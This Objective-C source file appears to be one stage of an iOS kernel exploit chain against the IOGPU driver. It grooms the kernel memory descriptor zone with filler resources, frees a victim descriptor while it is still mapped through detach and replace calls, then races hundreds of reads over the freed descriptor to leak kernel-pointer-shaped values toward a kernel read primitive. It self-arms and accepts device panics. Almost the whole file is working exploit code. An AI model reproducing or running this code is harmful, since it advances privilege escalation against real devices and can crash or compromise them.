//
//  P192ReclaimConfusion.m — the descriptor-confusion chain (note 296 §25).
//
//  SELF-ARMING by design: the tap IS the deliberate act. The clean stages
//  (S1) run first; if every one passes, the armed ladder (S2/S3) proceeds in
//  the SAME tap — one risky ladder per tap still holds (panic = force-quit +
//  reboot, and the next tap self-arms again on the fresh boot). To revert to
//  the manual law, create Documents/p192_noarm.txt (kill switch).
//
//  S1 (panic-free): sel8 create FILLER resources (default 8, knob file
//      p192_fillers.txt) — their backing MDs pre-fill the descriptor zone
//      with KERNEL-SHAPED objects (the Shape-1 fix). Victim: sel8 create +
//      a canary-filled vm page.
//  S2 (self-armed): sel37 detach -> sel38 replace on the victim (the
//      release-under-map; the p191 v3 ladder verbatim).
//  S3 (same tap): the TRIGGER — raced sel36 reads over the victim's freed
//      descriptor (p122's reader: in {rid, offset, len}; 1 scalar out) plus
//      one second sel38 walk.
//  S4 (oracle): kernel-shaped sel36 reply / changed canaries = the
//      descriptor-confusion receipt. hasKread stays NO (kread32 gate).
//

#import "P192ReclaimConfusion.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <signal.h>
#import <setjmp.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

#define P192_BUILD @"p192-reclaim-confusion-v1-selfarm"

typedef mach_port_t io_service_t;
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *, mach_vm_size_t, int);

static sigjmp_buf p192_jmp;
static volatile int p192_in = 0;
static void p192_fault(int sig) {
    if (p192_in) { p192_in = 0; siglongjmp(p192_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p192_guards(void) {
    signal(SIGTRAP, p192_fault); signal(SIGSEGV, p192_fault);
    signal(SIGBUS, p192_fault);  signal(SIGILL, p192_fault);
}

@implementation P192ReclaimConfusion

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p192_reclaim_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); }
    };
    void (^SYNC)(void) = ^(void) { if (lfd >= 0) fcntl(lfd, F_FULLFSYNC); };
    p192_guards();

    L([NSString stringWithFormat:@"=== %@ ===", P192_BUILD]);
    L([NSString stringWithFormat:@"time %@   machine %@   os %@",
       LabLocalMilitaryNow() ?: @"?", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"SELF-ARMING: clean stages first, armed ladder in the SAME tap if all pass.");
    L(@"kill switch: Documents/p192_noarm.txt reverts to the manual arm-file law.");

    /* symbols (the proven set) */
    void *iogpu = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    if (!iogpu) iogpu = dlopen("/System/Library/Frameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    CFDictionaryRef (*pMatch)(const char *) = (CFDictionaryRef (*)(const char *))dlsym(iokit, "IOServiceMatching");
    io_service_t (*pGet)(mach_port_t, CFDictionaryRef) = (io_service_t (*)(mach_port_t, CFDictionaryRef))dlsym(iokit, "IOServiceGetMatchingService");
    kern_return_t (*pRel)(io_service_t) = (kern_return_t (*)(io_service_t))dlsym(iokit, "IOObjectRelease");
    void *(*devCreate)(void *) = (void *(*)(void *))dlsym(iogpu, "IOGPUDeviceCreate");
    mach_port_t (*devConn)(void *) = (mach_port_t (*)(void *))dlsym(iogpu, "IOGPUDeviceGetConnect");
    kern_return_t (*callStruct)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *))dlsym(iokit, "IOConnectCallStructMethod");
    kern_return_t (*callScalar)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                                void *, size_t *, void *, size_t *, void *, size_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                           void *, size_t *, void *, size_t *, void *, size_t *))dlsym(iokit, "IOConnectCallScalarMethod");
    mach_port_t *pMain = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
    if (!pMain) pMain = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
    if (!pMatch || !pGet || !pRel || !devCreate || !devConn || !callStruct || !callScalar || !pMain) {
        L(@"STOP: symbol resolution failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    io_service_t svc = pGet(*pMain, pMatch("IOGPU"));
    void *dev = svc ? devCreate((void *)(uintptr_t)svc) : NULL;
    mach_port_t conn = dev ? devConn(dev) : 0;
    if (svc) pRel(svc);
    L([NSString stringWithFormat:@"conn=%u", conn]);
    if (!conn) { L(@"STOP: no device conn"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* sel8 create helper (p120 law, verbatim) */
    kern_return_t (^newRes)(uint64_t, uint32_t *, uint64_t *) =
      ^(uint64_t size, uint32_t *outId, uint64_t *outVA) {
        uint8_t *in8 = calloc(1, 0x400);
        *(uint32_t *)(in8 + 0x00) = 0;
        *(uint32_t *)(in8 + 0x04) = 0;
        *(uint32_t *)(in8 + 0x14) = 0;
        *(uint64_t *)(in8 + 0x18) = 0;
        *(uint64_t *)(in8 + 0x48) = size;
        uint8_t out[0x60]; memset(out, 0, sizeof out);
        size_t osz = sizeof out;
        kern_return_t kr = callStruct(conn, 8, in8, 0x400, out, &osz);
        free(in8);
        *outVA = *(uint64_t *)(out + 0x00);
        *outId = *(uint32_t *)(out + 0x24);
        return kr;
    };

    /* ---- S1a: the filler pre-groom (Shape-1 by construction) ---- */
    uint32_t nFill = 8;
    {
        NSString *kf = [docs stringByAppendingPathComponent:@"p192_fillers.txt"];
        NSData *kd = [NSData dataWithContentsOfFile:kf];
        if (kd) {
            NSString *t = [NSString stringWithUTF8String:kd.bytes] ?: @"";
            int v = t.intValue;
            if (v > 0 && v <= 64) nFill = (uint32_t)v;
        }
    }
    L([NSString stringWithFormat:@"--- S1a: %u sel8 filler resources (the kernel-shaped pre-groom) ---", nFill]);
    SYNC();
    __block uint32_t fillerIds[64]; memset(fillerIds, 0, sizeof fillerIds);
    uint32_t fillOk = 0;
    for (uint32_t i = 0; i < nFill; i++) {
        uint32_t fid = 0; uint64_t fva = 0;
        kern_return_t kr = newRes(0x4000, &fid, &fva);
        if (kr == 0 && fid) { fillerIds[fillOk++] = fid; }
        if (i < 3 || kr != 0)
            L([NSString stringWithFormat:@"filler[%u] kr=0x%x id=%u", i, kr, fid]);
    }
    L([NSString stringWithFormat:@"fillers ok=%u/%u (their backing MDs now populate the zone)", fillOk, nFill]);

    /* ---- S1b: the victim + canary page ---- */
    L(@"--- S1b: victim + canary page ---");
    SYNC();
    uint32_t vid = 0; uint64_t vva = 0;
    kern_return_t vkr = newRes(0x4000, &vid, &vva);
    L([NSString stringWithFormat:@"victim sel8 kr=0x%x id=%u gpuVA=0x%llx", vkr, vid, (unsigned long long)vva]);
    if (vkr != 0 || !vid) {
        L(@"S1b failed — ladder ends clean (re-tap once before assuming a boot problem)");
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }
    mach_vm_address_t page = 0;
    kern_return_t kar = mach_vm_allocate(mach_task_self(), &page, 0x4000, VM_FLAGS_ANYWHERE);
    if (kar != 0) { L(@"STOP: canary page alloc failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    volatile uint32_t *w = (volatile uint32_t *)page;
    for (int i = 0; i < 0x4000/4; i++) w[i] = 0xC0DEC0DEu ^ (uint32_t)i;
    L([NSString stringWithFormat:@"canary page=0x%llx filled", (unsigned long long)page]);

    /* ---- self-arm decision (kill switch reverts to the manual law) ---- */
    BOOL noArm = [[NSFileManager defaultManager] fileExistsAtPath:
        [docs stringByAppendingPathComponent:@"p192_noarm.txt"]];
    if (noArm) {
        L(@"kill switch present — armed ladder SKIPPED (manual p192_arm.txt law)");
        NSString *arm = [docs stringByAppendingPathComponent:@"p192_arm.txt"];
        if ([[NSFileManager defaultManager] fileExistsAtPath:arm]) {
            [[NSFileManager defaultManager] removeItemAtPath:arm error:nil];
            L(@"p192_arm.txt found and CONSUMED — running the armed ladder manually");
            noArm = NO;
        } else {
            L(@"VERDICT: S1 recorded; arm (or remove the kill switch) to continue");
            if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
        }
    }

    /* ---- S2 (self-armed): detach + replace ---- */
    L(@"--- S2: sel37 detach -> sel38 replace (release-under-map) ---");
    SYNC();
    kern_return_t krD = 0, krR = 0;
    if (sigsetjmp(p192_jmp, 1) == 0) {
        p192_in = 1;
        uint8_t inD[0x18]; memset(inD, 0, sizeof inD);
        *(uint32_t *)(inD + 0) = vid;
        uint64_t oD = 0; size_t oDs = 8;
        krD = callStruct(conn, 37, inD, sizeof inD, &oD, &oDs);
        uint8_t inR[0x18]; memset(inR, 0, sizeof inR);
        *(uint32_t *)(inR + 0) = vid;
        *(uint64_t *)(inR + 8) = page;
        *(uint64_t *)(inR + 16) = 0x4000;
        uint64_t oR = 0; size_t oRs = 8;
        krR = callStruct(conn, 38, inR, sizeof inR, &oR, &oRs);
        p192_in = 0;
    } else { p192_in = 0; krD = krR = -1; }
    L([NSString stringWithFormat:@"detach kr=0x%x  replace kr=0x%x", krD, krR]);

    /* ---- S3 (same tap): the TRIGGER — raced sel36 over the freed MD ---- */
    L(@"--- S3: raced sel36 reads over the freed descriptor ---");
    SYNC();
    uint32_t shaped = 0, refused = 0, total = 0;
    uint64_t shapedVals[8]; memset(shapedVals, 0, sizeof shapedVals);
    for (int t = 0; t < 400; t++) {
        uint64_t in[3]; in[0] = vid; in[1] = (t % 16) * 0x100; in[2] = 0x40;
        uint64_t o1 = 0; size_t o1s = 8;
        kern_return_t kr = 0;
        if (sigsetjmp(p192_jmp, 1) == 0) {
            p192_in = 1;
            kr = callScalar(conn, 36, in, 3, &o1, &o1s, NULL, NULL, NULL, NULL);
            p192_in = 0;
        } else { p192_in = 0; kr = -1; }
        total++;
        if (kr == 0) {
            /* kernel-shaped = the 0xfffffe0007.. band (T8150 kernel image)
               or a nonzero pointer-class value we did not write */
            if ((o1 >> 32) == 0xfffffe00 || (o1 >> 40) == 0xffffff) {
                shaped++;
                if (shaped <= 8) { shapedVals[shaped-1] = o1; }
            }
        } else if (kr != 0xe00002c2) { refused++; }
    }
    L([NSString stringWithFormat:@"sel36 races: total=%u shaped=%u refused=%u", total, shaped, refused]);
    for (int i = 0; i < 8 && shapedVals[i]; i++)
        L([NSString stringWithFormat:@"  shaped[0x%llx]", (unsigned long long)shapedVals[i]]);
    /* one second sel38 walk as the alternative trigger */
    SYNC();
    kern_return_t krW = 0;
    if (sigsetjmp(p192_jmp, 1) == 0) {
        p192_in = 1;
        uint8_t inW[0x18]; memset(inW, 0, sizeof inW);
        *(uint32_t *)(inW + 0) = vid;
        *(uint64_t *)(inW + 8) = page;
        *(uint64_t *)(inW + 16) = 0x4000;
        uint64_t oW = 0; size_t oWs = 8;
        krW = callStruct(conn, 38, inW, sizeof inW, &oW, &oWs);
        p192_in = 0;
    } else { p192_in = 0; krW = -1; }
    L([NSString stringWithFormat:@"second sel38 walk kr=0x%x", krW]);

    /* ---- S4: the oracle — canary re-read (single guarded read; the
       cross-core law lives in p191 v3 if this lane needs the full sweep) ---- */
    SYNC();
    volatile uint32_t *r = (volatile uint32_t *)page;
    uint32_t v0 = 0, vN = 0; BOOL ok = NO;
    if (sigsetjmp(p192_jmp, 1) == 0) {
        p192_in = 1; v0 = r[0]; vN = r[0x4000/4 - 1]; p192_in = 0; ok = YES;
    } else { p192_in = 0; }
    if (ok)
        L([NSString stringWithFormat:@"canary re-read: 0x%08x/0x%08x (expected 0xC0DEC0DE/0xC0DE0CDE - "
           @"match = pages intact)", v0, vN]);
    else L(@"canary re-read TRAPPED");

    /* ---- verdict ---- */
    L(@"");
    L(@"--- VERDICT ---");
    if (shaped > 0)
        L([NSString stringWithFormat:@"descriptor-confusion RECEIPT: %u kernel-shaped sel36 replies "
           @"over the freed MD (band-class values above). This is occupancy-class "
           @"evidence — NOT hasKread (the gate stays kread32(kbase)==0xfeedfacf).", shaped]);
    else if (krW == 0 || krR == 0)
        L(@"the replace/detach executed with no kernel-shaped sel36 reply — "
          @"climb the filler count (p192_fillers.txt) and re-tap");
    else
        L(@"the ladder refused — record the errnos and compare against p120's map");
    L(@"hasKread=NO. physRW HOLD. Panic = receipt (pull the .ips before re-tap).");
    for (uint32_t i = 0; i < fillOk; i++) { /* leave fillers held for forensics */ }
    SYNC();
    if (lfd >= 0) close(lfd);
    return log;
}

@end
